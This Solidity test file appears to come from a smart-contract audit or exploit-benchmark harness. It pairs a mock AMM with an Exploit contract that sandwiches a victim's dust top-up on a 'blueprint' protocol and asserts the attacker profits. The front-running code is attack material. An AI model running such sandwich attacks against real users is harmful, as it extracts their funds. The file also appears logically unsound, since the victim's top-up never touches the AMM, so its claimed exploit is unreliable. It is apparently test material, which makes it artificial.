// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SimpleAMM_9116_L02_r1 {
    MockERC20 public token0;
    MockERC20 public token1;
    uint256 public reserve0;
    uint256 public reserve1;

    constructor(address _t0, address _t1) {
        token0 = MockERC20(_t0);
        token1 = MockERC20(_t1);
    }

    function addLiquidity(uint256 a0, uint256 a1) external {
        token0.transferFrom(msg.sender, address(this), a0);
        token1.transferFrom(msg.sender, address(this), a1);
        reserve0 += a0;
        reserve1 += a1;
    }

    function swap0for1(uint256 a0In) external returns (uint256 a1Out) {
        token0.transferFrom(msg.sender, address(this), a0In);
        uint256 a0InWithFee = a0In * 997;
        a1Out = (a0InWithFee * reserve1) / (reserve0 * 1000 + a0InWithFee);
        reserve0 += a0In;
        reserve1 -= a1Out;
        token1.transfer(msg.sender, a1Out);
    }

    function swap1for0(uint256 a1In) external returns (uint256 a0Out) {
        token1.transferFrom(msg.sender, address(this), a1In);
        uint256 a1InWithFee = a1In * 997;
        a0Out = (a1InWithFee * reserve0) / (reserve1 * 1000 + a1InWithFee);
        reserve1 += a1In;
        reserve0 -= a0Out;
        token0.transfer(msg.sender, a0Out);
    }
}

contract Exploit_9116_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        // Deploy quote token and AMM (no funds move yet)
        MockERC20 quote = new MockERC20();
        SimpleAMM_9116_L02_r1 amm = new SimpleAMM_9116_L02_r1(address(mockToken), address(quote));

        // Register watchers before any funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _measureToken(address(quote));

        // Owner whitelists mockToken as payment token
        blueprint.addPaymentAddress(address(mockToken));

        // Seed AMM liquidity
        mockToken.mint(address(this), 1000e18);
        quote.mint(address(this), 1000e18);
        mockToken.approve(address(amm), type(uint256).max);
        quote.approve(address(amm), type(uint256).max);
        amm.addLiquidity(1000e18, 1000e18);

        // Victim has tokens and approves protocol
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker has quote tokens and approves AMM
        quote.mint(attacker, 100e18);
        vm.prank(attacker);
        quote.approve(address(amm), type(uint256).max);

        // Dust top-up amount
        uint256 dust = 1;

        // Front-run: attacker buys mockToken, pushing price up
        uint256 quoteBefore = quote.balanceOf(attacker);
        vm.prank(attacker);
        amm.swap1for0(10e18);

        // Victim tops up dust (direct ERC20 transfer, no AMM interaction)
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), dust);

        // Back-run: attacker sells all mockToken back
        uint256 mockBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        amm.swap0for1(mockBal);

        uint256 quoteAfter = quote.balanceOf(attacker);
        int256 profit = int256(quoteAfter) - int256(quoteBefore);

        // Harmful outcome: searcher should profit from sandwiching the top-up
        assertGt(profit, 0, "sandwich not profitable at dust value");
    }
}
